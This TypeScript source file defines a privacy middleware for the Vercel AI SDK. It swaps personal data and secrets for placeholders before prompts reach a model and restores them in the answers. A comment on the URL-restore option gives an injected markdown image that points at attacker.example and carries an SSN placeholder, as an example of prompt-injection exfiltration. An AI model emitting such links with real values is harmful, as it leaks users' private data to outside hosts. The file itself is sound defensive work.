// Vercel AI SDK middleware: the model sees placeholders, your code gets the
// real values back.
//
//   import { wrapLanguageModel } from "ai";
//   import { taintwardMiddleware } from "taintward/ai-sdk";
//
//   const model = wrapLanguageModel({ model: openai("gpt-4.1"), middleware: taintwardMiddleware() });
//
// On the way out, sensitive values become <PERSON_1>, <EMAIL_1> ... in every
// part of the prompt: texts, reasoning, tool calls, tool results, text files
// and the names of files (images and other files are not scanned). Also in the
// settings that go to the provider (instructions, metadata, the id of the end
// user). See ai-parts.ts, and history.ts for long conversations.
//
// On the way back they are restored in texts, reasoning, tool calls, sources
// and results of tools that the provider ran, also when streamed in pieces. Some
// parts of the answer get a mark in their provider details, which the next call
// needs when it runs in another process, see marks.ts.

import type {
  EmbeddingModelV4Middleware,
  LanguageModelV4CallOptions,
  LanguageModelV4GenerateResult,
  LanguageModelV4Middleware,
  LanguageModelV4StreamPart,
} from "@ai-sdk/provider";
import {
  answerBlock,
  earlierIn,
  goesBack,
  isKeptThere,
  isSummaryPart,
  itemsOf,
  keptBy,
  keysOf,
  mapDetails,
  mapFile,
  mapSettings,
  parsed,
  promptTurns,
  redactSettings,
  type Kept,
  type Part,
} from "./ai-parts.js";
import { Pieces, reportOn, type ReportOptions } from "./answer.js";
import { History, hasSigned, isClaude, mapAfter, messageTurn } from "./history.js";
import { MARK } from "./marks.js";
import { PlaceholderMap, PlaceholderRestoreError, noteFor, type RestoreReport, type StreamMode } from "./placeholders.js";
import { redactString, wholeWalk } from "./redact.js";

export interface TaintwardMiddlewareOptions extends ReportOptions {
  /** Send <PERSON_1> style placeholders (default). `false` sends [PII] / [SECRET] masks. */
  placeholders?: boolean;
  /** Add one system line asking the model to copy placeholders exactly (default true). */
  instruction?: boolean;
  /**
   * Share one map across calls, for example per conversation. By default each
   * call gets a new map; the prompt is redacted again on every call, so the
   * same value gets the same placeholder anyway.
   */
  map?: PlaceholderMap;
  /**
   * Also restore placeholders inside link and image addresses (default false,
   * or TAINTWARD_RESTORE_IN_URLS=1). Off, an injected
   * ![x](https://attacker.example/?d=<SSN_1>) keeps the placeholder instead
   * of carrying the real value out (gap G1). Ignored when `map` is given.
   */
  restoreInUrls?: boolean;
}

/** One call of a model, and what its answer needs. */
class Call {
  private readonly history: History;
  private readonly kept: Kept;
  private readonly provider: string;
  private readonly claude: boolean | undefined; // undefined: it can be, with another name
  private readonly json: boolean;

  constructor(
    private readonly params: LanguageModelV4CallOptions,
    { provider = "", modelId }: { provider?: string; modelId?: string },
    readonly options: TaintwardMiddlewareOptions,
  ) {
    const { prompt, providerOptions, responseFormat } = params;
    this.provider = provider;
    this.claude = /anthropic/i.test(provider) || (isClaude(modelId) ?? (/openai|azure|google/i.test(provider) ? false : undefined));
    this.json = responseFormat?.type === "json"; // a program reads the text then
    this.kept = keptBy(providerOptions);
    const { after, thread, summary } = this.kept;
    const before = after === undefined ? earlierIn(prompt) : [{ key: after, unseen: after }];
    const map = options.placeholders === false ? undefined : mapAfter(before, options.restoreInUrls, options.map);
    this.history = new History(map, { to: provider, steady: this.claude, after, keepsSystem: thread, cut: summary });
  }

  get map(): PlaceholderMap | undefined {
    return this.history.map;
  }

  /** The request without the user's data, and with the line that asks the model to copy the placeholders. */
  redact(): LanguageModelV4CallOptions {
    return wholeWalk(() => {
      const { prompt, providerOptions = {} } = this.params;
      const system: unknown[] = []; // some providers take one in the settings
      mapSettings(providerOptions, (_, text) => system.push(text), true);
      const { turns, join } = promptTurns(prompt, this.provider);
      const sent = this.history.redact([...system.map((text) => ({ ...messageTurn(text), noNote: true })), ...turns], system.length);
      const instructions = sent.splice(0, system.length).values();
      const settings = mapSettings(providerOptions, () => instructions.next().value, true);
      return {
        ...this.params,
        prompt: this.withLine(join(sent, this.kept.after === undefined ? this.map : undefined)),
        ...(this.params.providerOptions && { providerOptions: redactSettings(settings, this.map, false) }),
      } as LanguageModelV4CallOptions;
    });
  }

  private withLine(prompt: Part[]): Part[] {
    const found = this.options.instruction === false ? undefined : this.history.line();
    if (!found) return prompt;
    const { line, place } = found;
    if (place !== undefined) {
      const note = { type: "text", text: noteFor(line) };
      const message = prompt[place]!;
      return message.role === "user"
        ? prompt.with(place, { ...message, content: [...message.content, note] })
        : prompt.toSpliced(place + 1, 0, { role: "user", content: [note] }); // the provider puts it behind the results
    }
    // Behind the system prompt, which can be in the provider's cache for many
    // conversations. As a part of it, because some models take only one. (Not
    // Claude: there each message of it is a text of its own, with a cache mark.)
    const first = prompt.findIndex((m) => m.role !== "system");
    const at = first < 0 ? prompt.length : first;
    const last = prompt[at - 1];
    if (last && !last.providerOptions && !this.claude) return prompt.with(at - 1, { ...last, content: `${last.content}\n\n${line}` });
    return prompt.toSpliced(at, 0, { role: "system", content: line });
  }

  /** The answer with the real values. */
  restore(result: LanguageModelV4GenerateResult): LanguageModelV4GenerateResult {
    const { structuredOutputText: text, providerMetadata } = result;
    const pieces = new Pieces(this.map);
    const content = result.content.map((part, i) => this.marked(part, this.part(part, pieces, String(i))));
    const out = {
      ...result,
      content,
      ...(text !== undefined && { structuredOutputText: pieces.text("output", text, this.json ? "json" : "text") }),
      ...(providerMetadata && { providerMetadata: pieces.whole(providerMetadata) }),
    };
    reportOn(pieces.raw.values(), this.map, this.options);
    this.remember(result.content, content);
    this.keep(result.response?.id, providerMetadata, result.content, content);
    return out as LanguageModelV4GenerateResult;
  }

  /** A part of the answer that does not come in pieces. */
  part(part: Part, pieces: Pieces, key: string): Part {
    const out = this.about(part, pieces);
    switch (part.type) {
      case "text":
      case "reasoning":
        return { ...out, text: pieces.text(key, part.text, this.modeOf(part)) };
      case "tool-call":
        return { ...out, input: this.input(part, pieces) };
      case "tool-result":
        return { ...out, ...pieces.whole({ result: part.result }) };
      case "source":
        return { ...pieces.whole(part), ...(part.providerMetadata && { providerMetadata: out.providerMetadata }) };
      case "file":
      case "reasoning-file":
        return { ...out, data: mapFile(part.data, part.mediaType, (text) => pieces.text(key, text, "text")) };
      default:
        return out;
    }
  }

  /**
   * `gave`, with a mark for the calls after this one: if the provider needs what
   * the model wrote again exactly, or has stored it.
   */
  marked(wrote: Part, gave: Part): Part {
    const needed = this.claude ? WRITTEN.has(wrote.type) : this.map && !this.map.isBlank && isKeptThere(wrote);
    const mark = needed && goesBack(wrote) ? this.history.mark(answerBlock(wrote), answerBlock(gave)) : undefined;
    return mark ? { ...gave, providerMetadata: { ...gave.providerMetadata, [MARK]: mark } } : gave;
  }

  /** What stands next to the text of a part or of a piece. */
  about(part: Part, pieces: Pieces): Part {
    const { citations, providerMetadata: details } = part;
    if (!citations && !details) return part;
    return {
      ...part,
      ...(citations && { citations: pieces.whole(citations) }),
      ...(details && { providerMetadata: mapDetails(details, (text) => pieces.whole(text)) }),
    };
  }

  /** The input of a tool is JSON, also when it is only a text. */
  private input({ input, toolCallId }: Part, pieces: Pieces): string {
    const key = `tool-input:${toolCallId}`;
    const text = parsed(input);
    return typeof text === "string" && text !== input ? JSON.stringify(pieces.text(key, text, "text")) : pieces.text(key, input, "json");
  }

  /** Claude's reasoning is signed, and a summary has to go back as it came. */
  modeOf(part: Part): StreamMode {
    if (part.type === "reasoning" ? this.claude !== false : isSummaryPart(part)) return "exact";
    return this.json && part.type === "text" ? "json" : "text";
  }

  /** `wrote`, `gave`: parts of the answer, as the model wrote them and as the application gets them. */
  remember(wrote: readonly Part[], gave: readonly Part[]): void {
    this.history.remember(...blocksOf(wrote, gave));
  }

  /** The answer is complete, and the provider may keep the conversation with it. */
  keep(id: unknown, about: unknown, wrote: readonly Part[], gave: readonly Part[]): void {
    this.history.keep(keysOf(this.kept, id, about, wrote), ...blocksOf(wrote, gave), itemsOf(this.kept, wrote));
  }
}

const WRITTEN = new Set(["text", "reasoning", "tool-call", "tool-result"]);

const blocksOf = (wrote: readonly Part[], gave: readonly Part[]) =>
  [wrote, gave].map((parts) => parts.filter((_, i) => goesBack(wrote[i]!)).map(answerBlock)) as [unknown[], unknown[]];

const PIECE = /^(text|reasoning|tool-input)-(start|delta|end)$/;
const CONTENT = new Set(["custom", "file", "reasoning-file", "tool-call", "tool-result"]);

/** A streamed answer. The end of a text is held back while it can be the start of a placeholder. */
class Streamed {
  private readonly pieces: Pieces;
  private readonly wrote: Part[] = [];
  private readonly gave: Part[] = [];
  private readonly open = new Map<string, { kind: string; id: string; mode: StreamMode; wrote: Part; gave: Part }>();
  private remembered = 0; // so many of the parts
  private id: unknown;
  private over = false;

  constructor(private readonly call: Call) {
    this.pieces = new Pieces(call.map);
  }

  next(part: Part): Part[] {
    const [, kind, when] = PIECE.exec(part.type) ?? [];
    if (kind) return this.piece(part, kind, when!);
    if (part.type === "finish") return [...this.held(), ...this.finish(part)];
    if (part.type === "response-metadata") this.id = part.id ?? this.id;
    // Not every provider ends the input of a tool before the call.
    const rest = part.type === "tool-call" ? this.held(`tool-input:${part.toolCallId}`) : [];
    const out = this.call.marked(part, this.call.part(part, this.pieces, `${this.gave.length}`));
    if (CONTENT.has(part.type) && !part.preliminary) this.add(part, out);
    return [...rest, out];
  }

  /** What is left when the stream is over without a "finish" part. */
  end(): Part[] {
    return this.over ? [] : [...this.held(), ...this.report()];
  }

  private add(wrote: Part, gave: Part): void {
    this.wrote.push(wrote);
    this.gave.push(gave);
  }

  private piece(part: Part, kind: string, when: string): Part[] {
    const key = `${kind}:${part.id}`;
    let text = this.open.get(key);
    if (!text) {
      const [wrote, gave] = [0, 1].map(() => ({ type: kind, text: "", providerMetadata: part.providerMetadata }) as Part) as [Part, Part];
      const mode = kind === "tool-input" ? (part.inputEncoding === "text" ? "text" : "json") : this.call.modeOf(wrote);
      this.open.set(key, (text = { kind, id: part.id, mode, wrote, gave }));
      if (kind !== "tool-input") this.add(wrote, gave);
    }
    // The newest details count, as in the AI SDK. A signature comes with an empty piece.
    const out = this.call.about(part, this.pieces);
    if (part.providerMetadata) [text.wrote.providerMetadata, text.gave.providerMetadata] = [part.providerMetadata, out.providerMetadata];
    if (when === "start") return [out];
    if (when === "delta") {
      const delta = this.pieces.push(key, part.delta, text.mode);
      text.wrote.text += part.delta;
      text.gave.text += delta;
      return delta || !part.delta || part.providerMetadata ? [{ ...out, delta }] : [];
    }
    const rest = this.held(key);
    this.open.delete(key);
    this.done(text.wrote);
    const { providerMetadata } = kind === "tool-input" ? out : this.call.marked(text.wrote, text.gave);
    return [...rest, providerMetadata ? { ...out, providerMetadata } : out];
  }

  /** The held end of this text, or of all. */
  private held(which?: string): Part[] {
    return this.pieces.holding().filter((key) => which === undefined || key === which).flatMap((key) => {
      const { kind, id, gave } = this.open.get(key)!;
      const delta = this.pieces.flush(key);
      gave.text += delta;
      return delta ? [{ type: `${kind}-delta`, id, delta }] : [];
    });
  }

  /** This part is complete: remember the ones up to it if it is signed. */
  private done(part: Part): void {
    const end = this.wrote.indexOf(part) + 1;
    if (end <= this.remembered || !hasSigned([answerBlock(part)])) return;
    this.call.remember(this.wrote.slice(this.remembered, end), this.gave.slice(this.remembered, end));
    this.remembered = end;
  }

  private finish(part: Part): Part[] {
    this.over = true;
    const { providerMetadata } = part;
    this.call.remember(this.wrote.slice(this.remembered), this.gave.slice(this.remembered));
    this.call.keep(this.id, providerMetadata, this.wrote, this.gave);
    return [...this.report(), providerMetadata ? { ...part, providerMetadata: this.pieces.whole(providerMetadata) } : part];
  }

  private report(): Part[] {
    try {
      reportOn(this.pieces.raw.values(), this.call.map, this.call.options, true);
      return [];
    } catch (error) {
      return [{ type: "error", error }];
    }
  }
}

/** Create the middleware. Pass it to `wrapLanguageModel` from "ai". */
export function taintwardMiddleware(options: TaintwardMiddlewareOptions = {}): LanguageModelV4Middleware {
  const calls = new WeakMap<object, Call>();
  return {
    specificationVersion: "v4",

    transformParams: async ({ params, model }) => {
      const call = new Call(params, model, options);
      const out = call.redact();
      calls.set(out, call);
      return out;
    },

    wrapGenerate: async ({ doGenerate, params }) => {
      const result = await doGenerate();
      return calls.get(params)?.restore(result) ?? result;
    },

    wrapStream: async ({ doStream, params }) => {
      const result = await doStream();
      const call = calls.get(params);
      if (!call) return result;
      const answer = new Streamed(call);
      const pass = (parts: Part[], out: TransformStreamDefaultController<LanguageModelV4StreamPart>) => {
        for (const part of parts) out.enqueue(part as LanguageModelV4StreamPart);
      };
      const restored = new TransformStream<LanguageModelV4StreamPart, LanguageModelV4StreamPart>({
        transform: (part, out) => pass(answer.next(part), out),
        flush: (out) => pass(answer.end(), out),
      });
      return { ...result, stream: result.stream.pipeThrough(restored) };
    },
  };
}

/**
 * Embedding middleware: the texts sent to the embedding model are masked
 * ([PII] / [SECRET]), because an embedding can be turned back into text close
 * to the original (destination rag). Masks, not placeholders, so the same
 * value looks the same in every document and query.
 *
 *   import { embedMany, wrapEmbeddingModel } from "ai";
 *   const model = wrapEmbeddingModel({ model: openai.embedding("text-embedding-3-small"),
 *                                      middleware: taintwardEmbeddingMiddleware() });
 *
 * Store the masked text too (`redactPayload(text, "rag")`), not the original.
 */
export function taintwardEmbeddingMiddleware(): EmbeddingModelV4Middleware {
  return {
    specificationVersion: "v4",
    transformParams: async ({ params }) => ({
      ...params,
      values: params.values.map((v) => redactString(v, "rag")),
      ...(params.providerOptions && { providerOptions: redactSettings(params.providerOptions, undefined) as typeof params.providerOptions }),
    }),
  };
}

export { PlaceholderMap, PlaceholderRestoreError, type RestoreReport };
